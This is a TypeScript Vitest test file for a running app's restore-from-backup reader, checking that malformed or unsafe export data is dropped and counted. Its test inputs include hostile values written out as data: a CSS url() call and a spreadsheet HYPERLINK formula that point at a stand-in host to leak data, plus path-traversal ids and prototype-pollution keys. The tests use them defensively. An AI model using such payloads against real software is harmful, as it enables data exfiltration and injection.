import { checkRunRecord, summarize } from '@plansays/engine';
import type { IsoDate } from '@plansays/engine';
import { afterEach, beforeEach, describe, expect, it, vi } from 'vitest';
import exampleJson from '../export/example-export.json';
import { EXPORT_VERSION } from '../export/json';
import { readRestoreFile } from './read';
import type { Missing } from '../export/collect';
import type { RestoreFile } from './read';

type Json = Record<string, any>; // eslint-disable-line @typescript-eslint/no-explicit-any

const today = '2026-12-16' as IsoDate;
const example = exampleJson as unknown as Json;
const clone = (): Json => structuredClone(example);
const read = (file: Json | string) =>
  readRestoreFile(typeof file === 'string' ? file : JSON.stringify(file), today);
const readFile = (file: Json): RestoreFile => {
  const result = read(file);
  if (typeof result === 'string') throw new Error(`refused: ${result}`);
  return result;
};

beforeEach(() => vi.spyOn(console, 'warn').mockImplementation(() => undefined));
afterEach(() => vi.restoreAllMocks());

// Everything but what an edit touched is still read
function expectRestOf(file: RestoreFile, except: readonly string[]) {
  const { training, pastPlans, fitness, runs, settings } = file.snapshot;
  if (!except.includes('training')) expect(training).toEqual(example.training);
  if (!except.includes('pastPlans')) expect(pastPlans).toEqual(example.pastPlans);
  if (!except.includes('fitness')) expect(fitness).toEqual(example.fitness);
  if (!except.includes('settings')) expect(settings).toEqual(example.settings);
  if (!except.includes('runs'))
    expect(runs.map((r) => r.id)).toEqual(['run-outdoor', 'run-treadmill']);
}

// A run session with a block
const runSession = (plan: Json): Json =>
  plan.weeks.flatMap((w: Json) => w.sessions).find((s: Json) => s.blocks?.length > 0);

const fail = (): never => {
  throw new Error('no such case');
};

const counts = (file: RestoreFile) =>
  file.unreadable.map(
    (m) =>
      `${m.kind}${m.id === undefined ? '' : `:${m.id}`}${m.count === undefined ? '' : `x${m.count}`}`,
  );

describe('readRestoreFile', () => {
  it('leaves out every plan of a file whose efforts are not efforts', () => {
    const evil = '0,url(https://evil.example/x)';
    const file = clone();
    runSession(file.training.plan).effort = evil;
    for (const past of file.pastPlans)
      runSession(past.plan).blocks[0].steps[0].target.effort = evil;
    const result = readFile(file);
    expect(result.planState).toBe('unreadable');
    expect(result.snapshot.training).toBeNull();
    expect(result.snapshot.pastPlans).toEqual([]);
    expect(file.pastPlans.length).toBeGreaterThan(0);
    expect(JSON.stringify(result)).not.toContain('evil');
    expectRestOf(result, ['training', 'pastPlans']);
  });

  it.each([
    '',
    '[]',
    'null',
    '{"format":"other","version":1}',
    '{"format":"plansays-export"}',
    '{"format":"plansays-export","version":"1"}',
    '{"format":"plansays-export","version":0}',
  ])('refuses %s as not an export', (text) => {
    expect(read(text)).toBe('notExport');
  });

  it('refuses a newer version', () => {
    expect(read({ ...clone(), version: EXPORT_VERSION + 1 })).toBe('newer');
  });

  it.each([1, 2, 3, 4])('refuses a file of test version %i', (version) => {
    expect(read({ ...clone(), version })).toBe('older');
  });

  it('reads the language, which is null for that of the device', () => {
    const file = clone();
    expect(readFile(file).snapshot.settings.language).toBeNull();
    expect(readFile(file).unreadable).toEqual([]);
    file.settings.language = 'hu';
    const result = readFile(file);
    expect(result.snapshot.settings.language).toBe('hu');
    expect(result.unreadable).toEqual([]);
    expectRestOf(result, ['settings']);
  });

  it('has no language when the file has none, as before there was a choice', () => {
    const file = clone();
    delete file.settings.language;
    const result = readFile(file);
    expect(result.snapshot.settings).not.toHaveProperty('language');
    expect(result.lost.size).toBe(0);
    expect(result.unreadable).toEqual([]);
    expectRestOf(result, ['settings']);
  });

  it('reads the start times', () => {
    const result = readFile(clone());
    expect(result.snapshot.startTimes).toEqual(example.startTimes);
  });

  it('reads a version 5 file, which has no start times', () => {
    const file = clone();
    file.version = 5;
    delete file.startTimes;
    const result = readFile(file);
    expect(result.snapshot).not.toHaveProperty('startTimes');
    expect(result.unreadable).toEqual([]);
    expectRestOf(result, []);
  });

  it.each([null, [], { x: '18:00' }, { '2026-12-16-race-1': '7:00' }])(
    'names start times it cannot read and reads the rest: %j',
    (startTimes) => {
      const result = readFile({ ...clone(), startTimes });
      expect(result.snapshot).not.toHaveProperty('startTimes');
      expect(counts(result)).toEqual(['startTimes']);
      expect([...result.lost]).toEqual(['startTimes']);
      expectRestOf(result, []);
    },
  );

  it('names activities that are missing', () => {
    const file = clone();
    delete file.activities;
    expect(counts(readFile(file))).toEqual(['activities']);
  });

  it('reads the activities', () => {
    const result = readFile(clone());
    expect(result.snapshot.activities.map((a) => a.id)).toEqual(['activity-yoga', 'activity-hike']);
    expect(result.snapshot.activities[1]).toEqual(example.activities[1]);
  });

  it('skips an invalid activity in the file and restores the rest', () => {
    const file = clone();
    file.activities[0].type = 'fishing';
    file.activities.push('x', { ...file.activities[1] });
    const result = readFile(file);
    expect(result.snapshot.activities.map((a) => a.id)).toEqual(['activity-hike']);
    expect(counts(result)).toEqual(['activityx3']);
    expect(result.lost.has('activity')).toBe(true);
  });

  it('names activities that are not a list', () => {
    const file = clone();
    file.activities = 'x';
    const result = readFile(file);
    expect(result.snapshot.activities).toEqual([]);
    expect(counts(result)).toEqual(['activities']);
  });

  it('reads the example export whole', () => {
    const file = readFile(clone());
    expect(file.planState).toBe('ok');
    expect(file.unreadable).toEqual([]);
    expect(file.incomplete).toBe(false);
    expect(file.lost.size).toBe(0);
    expect(file.exportedAt).toBe(example.exportedAt);
    expectRestOf(file, []);
    expect(file.tracks.get('run-outdoor')).toHaveLength(12);
    expect(file.tracks.has('run-treadmill')).toBe(false);
  });

  it('recomputes bests from the track', () => {
    const file = clone();
    file.runs[0].bests = [{ distanceM: 1000, timeS: 1 }];
    const { bests, ...fields } = example.runs[0];
    expect(bests).not.toEqual(file.runs[0].bests);
    const record = checkRunRecord(fields);
    const outdoor = readFile(file).snapshot.runs.find((r) => r.id === 'run-outdoor');
    expect(outdoor?.bests).toEqual(summarize(record).bests);
  });

  it.each([
    'Jan 1 2026 10:00 (,"=HYPERLINK(""http://evil.example/?""&G2,""Open"")",)',
    '=HYPERLINK("x") 1 Jan 2026 10:00',
  ])('leaves out a run that starts at %j', (start) => {
    const file = clone();
    file.runs[0].start = start;
    const result = readFile(file);
    expect(result.snapshot.runs.map((r) => r.id)).toEqual(['run-treadmill']);
    expect(counts(result)).toEqual(['runx1']);
  });

  it('keeps the checked bests of a run without a track', () => {
    const file = clone();
    const best = { distanceM: 1000, timeS: 300 };
    file.runs[0].track = [];
    file.runs[0].bests = [best];
    const outdoor = readFile(file).snapshot.runs.find((r) => r.id === 'run-outdoor');
    expect(outdoor?.hasTrack).toBe(false);
    expect(outdoor?.bests).toEqual([best]);
  });

  it('reads a file with no plan', () => {
    const file = clone();
    file.training = null;
    file.missing = [];
    const result = readFile(file);
    expect(result.planState).toBe('none');
    expect(result.snapshot.training).toBeNull();
    expect(result.incomplete).toBe(false);
    expectRestOf(result, ['training']);
  });

  it.each([[{ kind: 'plan' }], [{ kind: 'storedFiles' }]])(
    'reads a file whose plan was lost when it was written (%j)',
    (gap) => {
      const file = clone();
      file.training = null;
      file.missing = [gap];
      const result = readFile(file);
      expect(result.planState).toBe('unreadable');
      expect(result.incomplete).toBe(true);
      expect(result.lost.has(gap.kind as 'plan')).toBe(true);
      expectRestOf(result, ['training']);
    },
  );

  it('leaves out a plan that fails its checks', () => {
    const file = clone();
    file.training.plan.weeks = 'x';
    const result = readFile(file);
    expect(result.planState).toBe('unreadable');
    expect(result.snapshot.training).toBeNull();
    expect(counts(result)).toEqual(['plan']);
    expect(result.lost.has('plan')).toBe(true);
    expectRestOf(result, ['training']);
  });

  it.each([
    ['null fitness', (next: Json) => ({ ...next, fitness: null })],
    ['an empty object', () => ({})],
    [
      'a race result without a date',
      (next: Json) => ({
        ...next,
        fitness: { ...next.fitness, results: [{ distanceM: 10_000, timeS: 3000 }] },
      }),
    ],
  ])('leaves out a plan whose follower request is malformed (%s)', (_name, edit) => {
    const file = clone();
    file.training.plan.nextPlan = edit(file.training.plan.nextPlan);
    const result = readFile(file);
    expect(result.planState).toBe('unreadable');
    expect(counts(result)).toEqual(['plan']);
    expectRestOf(result, ['training']);
  });

  it.each([
    ['the plan id', (f: Json) => (f.training.id = '../x')],
    ['the id of the next plan', (f: Json) => (f.training.next.id = 'a/b')],
    ['a plan id that is not text', (f: Json) => (f.training.id = 7)],
  ])('leaves out a plan with an unsafe id (%s)', (_name, edit) => {
    const file = clone();
    edit(file);
    const result = readFile(file);
    expect(result.planState).toBe('unreadable');
    expect(result.snapshot.training).toBeNull();
    expectRestOf(result, ['training']);
  });

  it('drops a race plan id that is unsafe and keeps the plan', () => {
    const file = clone();
    const recovery = file.pastPlans.find((p: Json) => p.id === 'plan-recovery');
    file.training = {
      ...file.training,
      plan: recovery.plan,
      history: [],
      racePlanId: '../x',
    };
    delete file.training.next;
    const result = readFile(file);
    expect(result.planState).toBe('ok');
    expect(result.snapshot.training?.plan).toEqual(recovery.plan);
    expect(result.snapshot.training).not.toHaveProperty('racePlanId');
    expect(counts(result)).toEqual(['racePlanId']);
    expectRestOf(result, ['training']);
  });

  it('keeps a safe race plan id of a recovery', () => {
    const file = clone();
    const recovery = file.pastPlans.find((p: Json) => p.id === 'plan-recovery');
    file.training = {
      ...file.training,
      plan: recovery.plan,
      history: [],
      racePlanId: 'plan-race-1',
    };
    delete file.training.next;
    expect(readFile(file).snapshot.training?.racePlanId).toBe('plan-race-1');
  });

  it('leaves out a follower that is not an object, with a nextPlan gap', () => {
    const file = clone();
    file.training.next = 'x';
    const result = readFile(file);
    expect(result.planState).toBe('ok');
    expect(result.snapshot.training).not.toHaveProperty('next');
    expect(counts(result)).toEqual(['nextPlan']);
  });

  it('keeps the plan when its history is not a list, and says so', () => {
    const file = clone();
    file.training.history = 'x';
    const result = readFile(file);
    expect(result.planState).toBe('ok');
    expect(result.snapshot.training?.history).toEqual([]);
    expect(counts(result)).toEqual(['historyx1']);
  });

  it('leaves out past plans with an unsafe id or a bad plan, one gap each', () => {
    const file = clone();
    file.pastPlans[0].id = 'a.b';
    file.pastPlans[1].plan = { weeks: 'x' };
    const result = readFile(file);
    expect(result.snapshot.pastPlans.map((p) => p.id)).toEqual(['plan-race-1']);
    expect(counts(result)).toEqual(['pastPlan', 'pastPlan:plan-recovery']);
    expect(result.lost.has('pastPlan')).toBe(true);
    expectRestOf(result, ['pastPlans']);
  });

  it('leaves out a past plan that is not an object', () => {
    const file = clone();
    file.pastPlans.push(7);
    const result = readFile(file);
    expect(result.snapshot.pastPlans).toHaveLength(3);
    expect(counts(result)).toEqual(['pastPlan']);
  });

  it('keeps the first past plan of an id and counts the other', () => {
    const file = clone();
    const second = { ...structuredClone(file.pastPlans[1]), id: file.pastPlans[0].id };
    file.pastPlans = [file.pastPlans[0], second, file.pastPlans[2]];
    const result = readFile(file);
    expect(result.snapshot.pastPlans.map((p) => p.id)).toEqual(['plan-base', 'plan-race-1']);
    expect(result.snapshot.pastPlans[0]).toEqual(example.pastPlans[0]);
    expect(counts(result)).toEqual(['pastPlan:plan-base']);
  });

  it('leaves out a past plan archived at a time that is not a date', () => {
    const file = clone();
    file.pastPlans[0].archivedAt = 'soon';
    const result = readFile(file);
    expect(result.snapshot.pastPlans.map((p) => p.id)).toEqual(['plan-recovery', 'plan-race-1']);
    expect(counts(result)).toEqual(['pastPlan:plan-base']);
  });

  it('leaves out a history entry applied at a time that is not a date', () => {
    const file = clone();
    file.training.history[0].appliedAt = 'soon';
    const result = readFile(file);
    expect(result.snapshot.training?.history).toEqual([]);
    expect(counts(result)).toEqual(['historyx1']);
    expectRestOf(result, ['training']);
  });

  it('leaves out runs with an unsafe id, that are not objects or repeat an id, in one gap', () => {
    const file = clone();
    const [first, second] = file.runs;
    file.runs = [first, { ...second, id: '../../x' }, 7, { ...second, id: first.id }, second];
    const result = readFile(file);
    expect(result.snapshot.runs.map((r) => r.id)).toEqual(['run-outdoor', 'run-treadmill']);
    expect(counts(result)).toEqual(['runx3']);
    expect(result.lost.has('run')).toBe(true);
    expectRestOf(result, ['runs']);
  });

  it('keeps the first of two runs with one id', () => {
    const file = clone();
    const first = file.runs[0];
    file.runs = [first, { ...first, distanceM: 1 }];
    const result = readFile(file);
    expect(result.snapshot.runs).toHaveLength(1);
    expect(result.snapshot.runs[0]?.distanceM).toBe(first.distanceM);
  });

  it('keeps a run whose track has a bad point, without its track', () => {
    const file = clone();
    file.runs[0].track[3] = { t: 'x', d: 1 };
    const result = readFile(file);
    const outdoor = result.snapshot.runs.find((r) => r.id === 'run-outdoor');
    expect(outdoor?.hasTrack).toBe(false);
    expect(result.tracks.has('run-outdoor')).toBe(false);
    expect(counts(result)).toEqual(['track:run-outdoor']);
    expect(result.lost.has('track')).toBe(true);
  });

  it.each([
    ['runs', 'x', 'runs'],
    ['pastPlans', {}, 'pastPlans'],
    ['fitness', {}, 'fitness'],
  ])('reads %s that is not a list as empty', (field, value, kind) => {
    const file = clone();
    file[field] = value;
    const result = readFile(file);
    expect(counts(result)).toEqual([kind]);
    expect(result.lost.has(kind as 'runs')).toBe(true);
    const snapshot = result.snapshot as unknown as Json;
    expect(snapshot[field]).toEqual([]);
    expectRestOf(result, [field]);
  });

  it.each([
    ['theme', { theme: 'sepia' }],
    ['language', { language: 'fr' }],
    ['heartRate', { heartRate: { maxHr: 9999 } }],
    ['unit', { unit: 'furlong' }],
  ])('loses a setting that fails its check (%s)', (kind, edit) => {
    const file = clone();
    file.settings = { ...file.settings, ...edit };
    const result = readFile(file);
    expect([...result.lost]).toEqual([kind]);
    expect(counts(result)).toEqual([kind]);
    expectRestOf(result, ['settings']);
  });

  it('reads a unit that was never chosen as not lost', () => {
    const file = clone();
    file.settings.unit = null;
    const result = readFile(file);
    expect(result.snapshot.settings.unit).toBeNull();
    expect(result.lost.size).toBe(0);
    expect(result.unreadable).toEqual([]);
  });

  it('loses every setting of a file without settings', () => {
    const file = clone();
    delete file.settings;
    const result = readFile(file);
    expect([...result.lost].sort()).toEqual(['heartRate', 'theme', 'unit']);
    expect(result.unreadable.map((m) => m.kind).sort()).toEqual(['heartRate', 'theme', 'unit']);
    expectRestOf(result, ['settings']);
  });

  it('loses a setting that is absent from the settings', () => {
    const file = clone();
    delete file.settings.theme;
    expect([...readFile(file).lost]).toEqual(['theme']);
  });

  it('leaves out an exportedAt that is not a date', () => {
    const file = clone();
    file.exportedAt = 'x';
    expect(readFile(file)).not.toHaveProperty('exportedAt');
  });

  it('takes the gaps the file lists as lost, ignoring entries it cannot read', () => {
    const file = clone();
    file.missing = [
      { kind: 'track', id: 'run-outdoor' },
      { kind: 'bogus' },
      7,
      null,
      { kind: 'run', count: 2 },
    ];
    const result = readFile(file);
    expect(result.incomplete).toBe(true);
    expect([...result.lost].sort()).toEqual(['run', 'track']);
    expect(result.unreadable).toEqual([]);
  });

  it('counts a list of only unreadable entries as incomplete', () => {
    const file = clone();
    file.missing = [7];
    const result = readFile(file);
    expect(result.incomplete).toBe(true);
    expect(result.lost.size).toBe(0);
  });

  it.each([
    ['training', 7],
    ['training', []],
    ['settings', 'x'],
    ['runs', null],
    ['fitness', 'x'],
    ['pastPlans', null],
    ['missing', 'x'],
  ])('does not throw when %s is %j', (field, value) => {
    const file = clone();
    file[field] = value;
    expect(typeof read(file)).toBe('object');
  });

  it('does not throw when one value of the plan, a run or a past plan is replaced', () => {
    const hasBlocks = (s: Json) => Array.isArray(s.blocks) && s.blocks.length > 0 && s.warmup;
    const pick = (key: string | number, list: Json[]) => {
      if (key === 'weeks') return list.findIndex((w) => w.sessions.some(hasBlocks));
      if (key === 'sessions') return list.findIndex(hasBlocks);
      return 0;
    };
    const paths: (string | number)[][] = [];
    const walk = (value: unknown, path: (string | number)[], depth: number, key?: string) => {
      if (typeof value !== 'object' || value === null || depth > 14) return;
      const entries = Array.isArray(value)
        ? [[Math.max(pick(key ?? '', value), 0), value[Math.max(pick(key ?? '', value), 0)]]]
        : Object.entries(value);
      for (const [k, child] of entries) {
        const here = [...path, k as string | number];
        paths.push(here);
        walk(child, here, depth + 1, typeof k === 'string' ? k : key);
      }
    };
    walk(example, [], 0);
    expect(paths.some((p) => p.includes('target') && p.includes('blocks'))).toBe(true);
    expect(paths.some((p) => p.includes('warmup'))).toBe(true);
    for (const path of paths) {
      for (const bad of [null, 'x', {}]) {
        const file = clone();
        let at: any = file; // eslint-disable-line @typescript-eslint/no-explicit-any
        for (const key of path.slice(0, -1)) at = at[key];
        at[path[path.length - 1] as string] = bad;
        expect(() => read(file), JSON.stringify([path, bad])).not.toThrow();
      }
    }
  }, 60_000);

  it('never logs what the file holds', () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    const file = clone();
    file.pastPlans[0].plan = { secret: 'SECRET-VALUE' };
    file.runs[0].source = { bundleId: 'SECRET-VALUE', app: 'SECRET-VALUE', extra: 1 };
    readFile(file);
    expect(JSON.stringify(warn.mock.calls)).not.toContain('SECRET-VALUE');
  });

  describe('a session of the wrong shape', () => {
    const session = runSession;
    const edits: [string, (s: Json) => void][] = [
      ['blocks null', (s) => (s.blocks = null)],
      ['blocks "x"', (s) => (s.blocks = 'x')],
      ['a null block', (s) => (s.blocks = [null])],
      ['steps null', (s) => (s.blocks[0].steps = null)],
      ['steps "x"', (s) => (s.blocks[0].steps = 'x')],
      ['a null step', (s) => (s.blocks[0].steps = [null])],
      ['a null target', (s) => (s.blocks[0].steps[0].target = null)],
      ['a null warm-up', (s) => (s.warmup = null)],
      ['a null warm-up target', (s) => (s.warmup = { ...s.blocks[0].steps[0], target: null })],
      ['repeat 1e15', (s) => (s.blocks[0].repeat = 1e15)],
      ['repeat 1e7', (s) => (s.blocks[0].repeat = 1e7)],
      ['repeat 201', (s) => (s.blocks[0].repeat = 201)],
      ['repeat 0', (s) => (s.blocks[0].repeat = 0)],
      ['repeat 1.5', (s) => (s.blocks[0].repeat = 1.5)],
    ];
    const places: Record<string, [(f: Json, edit: (s: Json) => void) => void, Missing['kind']]> = {
      'the current plan': [(f, edit) => edit(session(f.training.plan)), 'plan'],
      'the next plan': [(f, edit) => edit(session(f.training.next.plan)), 'nextPlan'],
      'a past plan': [(f, edit) => edit(session(f.pastPlans[2].plan)), 'pastPlan'],
      'a history entry': [(f, edit) => edit(session(f.training.history[0].before)), 'history'],
    };
    const cases = Object.keys(places).flatMap((place) =>
      edits.map(([name]) => [place, name] as const),
    );

    it.each(cases)('leaves out %s with %s', (place, name) => {
      const [put, kind] = places[place] ?? fail();
      const [, edit] = edits.find(([n]) => n === name) ?? fail();
      const file = clone();
      put(file, edit);
      const started = Date.now();
      const result = readFile(file);
      expect(Date.now() - started).toBeLessThan(2000);
      expect(result.unreadable.map((m) => m.kind)).toContain(kind);
      if (kind === 'plan') expect(result.snapshot.training).toBeNull();
      if (kind === 'nextPlan') expect(result.snapshot.training?.next).toBeUndefined();
      if (kind === 'pastPlan') {
        expect(result.snapshot.pastPlans.map((p) => p.id)).not.toContain('plan-race-1');
      }
      if (kind === 'history') expect(result.snapshot.training?.history).toEqual([]);
    });
  });

  describe('what the file says never reaches the log', () => {
    const secret = 'SECRET-VALUE';
    const logged = (file: Json) => {
      const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
      const result = readFile(file);
      expect(JSON.stringify(warn.mock.calls)).not.toContain(secret);
      return result;
    };

    it('a plan that passes the shape check and fails the plan checks', () => {
      const file = clone();
      runSession(file.training.plan).templateId = secret;
      expect(logged(file).planState).toBe('unreadable');
    });

    it('a past plan', () => {
      const file = clone();
      runSession(file.pastPlans[2].plan).templateId = secret;
      expect(logged(file).snapshot.pastPlans.map((p) => p.id)).not.toContain('plan-race-1');
    });

    it('a history entry', () => {
      const file = clone();
      runSession(file.training.history[0].before).templateId = secret;
      expect(logged(file).snapshot.training?.history).toEqual([]);
    });

    it('the plan that follows', () => {
      const file = clone();
      runSession(file.training.next.plan).templateId = secret;
      expect(logged(file).snapshot.training?.next).toBeUndefined();
    });

    it('a follower that does not follow', () => {
      const file = clone();
      file.training.next.plan.request.startDate = secret;
      expect(logged(file).snapshot.training?.next).toBeUndefined();
    });

    it('a lined-up request', () => {
      const file = clone();
      file.training.linedUp = { ...file.training.linedUp, kind: secret };
      expect(logged(file).snapshot.training?.linedUp).toBeUndefined();
    });

    it('a fitness entry', () => {
      const file = clone();
      file.fitness[0].vdot = secret;
      expect(logged(file).snapshot.fitness).toEqual([]);
    });

    it('a heart-rate setting', () => {
      const file = clone();
      file.settings.heartRate = { maxHr: secret };
      expect([...logged(file).lost]).toEqual(['heartRate']);
    });
  });

  it('does not take the name of an inherited property for a kind of gap', () => {
    const file = clone();
    file.missing = [{ kind: 'toString' }, { kind: 'constructor' }, { kind: '__proto__' }];
    const result = readFile(file);
    expect(result.lost.size).toBe(0);
    expect(result.incomplete).toBe(true);
  });

  it.each([
    ['unit', ['mi']],
    ['unit', { toString: 'x' }],
    ['theme', ['dark']],
    ['theme', { toString: 'x' }],
    ['language', ['hu']],
  ])('loses the %s setting when it is %j and not text', (kind, value) => {
    const file = clone();
    file.settings[kind] = value;
    const result = readFile(file);
    expect([...result.lost]).toEqual([kind]);
    expect(counts(result)).toEqual([kind]);
  });

  it('counts the history entries beyond the cap as lost', () => {
    const file = clone();
    const entry = file.training.history[0];
    file.training.history = Array.from({ length: 23 }, (_, i) => ({ ...entry, id: `h${i}` }));
    file.pastPlans[2].history = Array.from({ length: 21 }, (_, i) => ({ ...entry, id: `p${i}` }));
    const result = readFile(file);
    expect(result.snapshot.training?.history).toHaveLength(20);
    expect(counts(result)).toEqual(['historyx3', 'history:plan-race-1x1']);
    expect(result.lost.has('history')).toBe(true);
  });

  describe('two history entries with one id', () => {
    // The copy holds a plan with a log whose logged run session is damaged
    const damaged: [string, (s: Json) => void][] = [
      ['a null step target', (s) => (s.blocks[0].steps[0].target = null)],
      ['null steps', (s) => (s.blocks[0].steps = null)],
      ['a null warm-up', (s) => (s.warmup = null)],
      ['blocks "x"', (s) => (s.blocks = 'x')],
      ['blocks {}', (s) => (s.blocks = {})],
    ];
    const withCopy = (history: Json[], edit: (s: Json) => void): Json[] => {
      const copy = structuredClone(example.training.plan);
      const logged = copy.log[0].sessionId;
      edit(copy.weeks.flatMap((w: Json) => w.sessions).find((s: Json) => s.id === logged));
      return [history[0] as Json, { ...structuredClone(history[0]), before: copy }];
    };

    it.each(damaged)('in the current plan, with %s', (_name, edit) => {
      const file = clone();
      file.training.history = withCopy(file.training.history, edit);
      const result = readFile(file);
      expect(result.snapshot.training?.history).toHaveLength(1);
      expect(counts(result)).toEqual(['historyx1']);
    });

    it.each(damaged)('in a past plan, with %s', (_name, edit) => {
      const file = clone();
      file.pastPlans[2].history = withCopy(file.training.history, edit);
      const result = readFile(file);
      expect(result.snapshot.pastPlans[2]?.history).toHaveLength(1);
      expect(counts(result)).toEqual(['history:plan-race-1x1']);
    });
  });

  it('logs no key name taken from the file', () => {
    const warn = vi.spyOn(console, 'warn').mockImplementation(() => undefined);
    const file = clone();
    file.fitness[0].SECRET = 1;
    file.settings.heartRate = { SECRET: 1 };
    file.training.linedUp = { ...file.training.linedUp, SECRET: 1 };
    file.training.plan.request.SECRET = 1;
    const result = readFile(file);
    expect(result.lost.has('fitness')).toBe(true);
    expect(result.lost.has('heartRate')).toBe(true);
    expect(result.snapshot.training).toBeNull();
    expect(JSON.stringify(warn.mock.calls)).not.toContain('SECRET');
  });

  it('counts history beyond the cap only for a plan that was kept', () => {
    const file = clone();
    const entry = file.training.history[0];
    const many = (prefix: string) =>
      Array.from({ length: 22 }, (_, i) => ({ ...entry, id: `${prefix}${i}` }));
    file.training.plan.weeks = 'x';
    file.training.history = many('h');
    file.pastPlans[2].plan = { weeks: 'x' };
    file.pastPlans[2].history = many('p');
    file.pastPlans[1].history = many('q');
    const result = readFile(file);
    expect(counts(result)).toEqual([
      'plan',
      'pastPlan:plan-race-1',
      'history:plan-recovery' + 'x2',
    ]);
  });
});
